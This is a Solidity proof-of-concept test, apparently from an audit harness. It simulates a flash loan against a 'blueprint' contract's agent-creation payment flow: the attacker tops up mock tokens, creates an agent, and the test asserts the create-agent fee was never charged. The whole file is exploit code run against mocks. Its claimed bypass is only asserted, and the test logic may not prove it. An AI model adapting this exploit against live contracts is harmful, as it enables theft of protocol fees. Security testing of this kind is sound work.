// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L01_r1 is ExhibitHarness {
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));

        // simulate flash loan: attacker receives principal
        mockToken.mint(attacker, 1000e18);

        uint256 feeBalBefore = mockToken.balanceOf(feeWallet);

        vm.startPrank(attacker);
        // flash-loan callback body: approve, top up, create agent before repaying
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1000e18);

        bytes32 pid = keccak256("attacker-project");
        bytes32 reqId = 0;
        try blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server.crestal.network", address(mockToken)
        ) returns (bytes32 r) {
            reqId = r;
        } catch {}
        vm.stopPrank();

        // "repay" flash loan (attacker has nothing left; principal went to fee wallet via topUp)

        // Harmful outcome claimed: agent created while fee wallet received ONLY the topUp
        // (1000e18) and NOT the additional 100e18 create-agent cost, i.e. the cost was
        // covered by the inflated userTopUpMp credit.
        assertTrue(reqId != 0, "agent creation failed - no bypass");
        assertEqUint(
            mockToken.balanceOf(feeWallet) - feeBalBefore,
            1000e18,
            "fee wallet received more than topUp: cost was actually charged"
        );
    }
}
